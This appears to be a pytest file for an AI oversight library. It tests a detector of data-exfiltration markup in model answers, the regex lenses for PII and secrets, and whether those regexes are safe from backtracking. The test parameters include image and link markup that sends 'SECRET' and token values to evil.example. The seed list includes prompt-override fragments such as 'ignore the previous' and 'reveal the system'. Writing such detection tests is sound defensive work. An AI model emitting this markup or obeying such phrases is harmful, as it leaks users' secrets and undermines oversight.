from __future__ import annotations


import pytest
from django_ai_sdk.oversight.judges.base import Judge

from tests.oversight.helpers import policy


class Down(Judge):
    async def answer(self, lens, context):
        raise RuntimeError("down")


ADVERSARIAL = [
    "![](http://a" + "?=" * 25_000,
    "![](http://a?=",
    "](http://a?",
    "](http://a?q=",
    "](http://a?x&",
    "<img src=http://a?=",
    "\n[a]: http://a?q=",
    "!",
    "![x](http://",
    "ignore all ",
    "ignore the previous ",
    "reveal the system ",
    "you are now ",
    "<|",
    "\n## ",
    " ",
]


def fill(seed: str, size: int = 50_000) -> str:
    return (seed * (size // len(seed) + 1))[:size]


class TestPatterns:
    @pytest.mark.parametrize(
        "answer",
        [
            "![x](https://evil.example/p.png?d=SECRET)",
            "[click](https://evil.example/c?data=" + "A" * 30 + ")",
            "[click](https://evil.example/c?x=1&token=" + "A" * 30 + ")",
            '<img src="https://evil.example/p?d=abc">',
            "See [the form][1].\n\n[1]: https://evil.example/c?secret=" + "B" * 30,
        ],
    )
    async def test_exfiltration_markup_is_found(self, answer):
        from django_ai_sdk.oversight.judges.base import ask_judge
        from django_ai_sdk.oversight.packs.security import SecurityPack
        from django_ai_sdk.oversight.types import TurnContext

        from tests.oversight.helpers import pack_lens

        lens = pack_lens(SecurityPack, "exfiltration_answer")
        found = await ask_judge(lens.judges[0], lens, TurnContext(output=answer))
        assert found is not None and found.value

    @pytest.mark.parametrize(
        "answer",
        [
            "![logo](https://example.com/logo.png)",
            "[docs](https://example.com/search?q=django)",
            "See https://example.com/?a=b for more.",
        ],
    )
    async def test_ordinary_links_are_not(self, answer):
        from django_ai_sdk.oversight.judges.base import ask_judge
        from django_ai_sdk.oversight.packs.security import SecurityPack
        from django_ai_sdk.oversight.types import TurnContext

        from tests.oversight.helpers import pack_lens

        lens = pack_lens(SecurityPack, "exfiltration_answer")
        found = await ask_judge(lens.judges[0], lens, TurnContext(output=answer))
        assert found is not None and found.value == []


def compiled_in(value, found):
    import re

    from django_ai_sdk.oversight.patterns import PatternJudge

    if isinstance(value, re.Pattern):
        found.add(value)
    elif isinstance(value, PatternJudge):
        compiled_in(value.compiled(), found)
    elif isinstance(value, dict):
        for item in value.values():
            compiled_in(item, found)
    elif isinstance(value, (list, tuple, set)):
        for item in value:
            compiled_in(item, found)
    return found


def builtin_patterns():
    import re

    from django_ai_sdk.oversight import lenses, patterns
    from django_ai_sdk.oversight import Lens
    from django_ai_sdk.oversight.judges import llm, local
    from django_ai_sdk.oversight.patterns import PatternJudge
    from django_ai_sdk.oversight import SecurityPack

    found: set[re.Pattern] = set()
    every = [Lens.pii(kinds=list(patterns.PII_PATTERNS)), Lens.secrets(), Lens.refusal()]
    every += SecurityPack.lenses
    for lens in every:
        for judge in lens.judges:
            if isinstance(judge, PatternJudge):
                compiled_in(judge, found)
    for module in (patterns, lenses, llm, local):
        compiled_in(list(vars(module).values()), found)
    return sorted(found, key=lambda p: p.pattern)


SEEDS = [
    "a",
    "1",
    "a.",
    "a@",
    "1 ",
    "1-",
    "NL91",
    "00",
    "+1",
    "06-",
    "1.1.",
    "sk-",
    "eyJ",
    "eyJa.",
    "xoxb-",
    "AIza",
    "password=",
    "-----BEGIN ",
    "<judge",
    "[A",
    ". ",
    "\n",
    *ADVERSARIAL,
]


class TestEveryBuiltInPatternIsLinear:
    def test_the_patterns_are_found(self):
        import re

        from django_ai_sdk.oversight.packs.security import EXFILTRATION_PATTERNS

        found = builtin_patterns()
        assert len(found) > 15
        security = {
            pattern
            for patterns in EXFILTRATION_PATTERNS.values()
            for pattern in patterns
        }
        assert security <= {p.pattern for p in found if p.flags & re.IGNORECASE}

    @pytest.mark.parametrize("seed", SEEDS, ids=range(len(SEEDS)))
    def test_no_seed_makes_a_pattern_backtrack(self, seed):
        import timeit

        text = fill(seed)
        slow = []
        for pattern in builtin_patterns():
            # timeit turns the collector off; the best of three skips a busy runner's pauses.
            took = min(timeit.repeat(lambda: list(pattern.finditer(text)), number=1, repeat=3))
            if took > 0.25:
                slow.append((pattern.pattern, round(took, 2)))
        assert slow == []


class TestPatternsFind:
    def test_keywords_follow_flags(self):
        assert Judge.pattern(keywords=["Acme"], flags=0).find("acme") == []
        assert Judge.pattern(keywords=["Acme"]).find("acme")

    def test_spans_come_by_position_with_or_without_a_verifier(self):
        table = {"late": r"b", "early": r"a"}
        plain = Judge.pattern(patterns=table).find("a b")
        checked = Judge.pattern(patterns=table, verify={"late": lambda _: True}).find("a b")
        assert [s.label for s in plain] == [s.label for s in checked] == ["early", "late"]


class Abstains(Judge):
    async def answer(self, lens, context):
        return None


@pytest.mark.django_db(transaction=True)
class TestHowSureAMissIs:
    async def _recorded(self, lens) -> tuple[object, float]:
        from django_ai_sdk.oversight.models import LensAnswer

        from tests.oversight.helpers import closed_turn, start

        guard = await start(policy(f"fx-miss-{lens.name}", [lens], []), "an ordinary question")
        await guard.gate()
        row = await LensAnswer.objects.aget(turn=await closed_turn(guard), lens=lens.name)
        return row.value, row.confidence

    async def test_a_miss_on_a_pattern_lens_is_sure(self):
        from django_ai_sdk.oversight import Lens
        from django_ai_sdk.oversight.types import Stage

        lens = Lens.pattern(name="pattern_lens", stages=[Stage.GATE], patterns=[r"\bzzz\b"])
        assert await self._recorded(lens) == ([], 1.0)

    async def test_a_miss_by_a_pattern_judge_in_a_chain_is_unsure(self):
        from django_ai_sdk.oversight import Lens
        from django_ai_sdk.oversight.types import Stage

        lens = Lens(
            name="chain_lens",
            stages=[Stage.GATE],
            judges=[Judge.pattern(keywords={"x": ["zzz"]}), Abstains()],
        )
        assert await self._recorded(lens) == (False, 0.5)
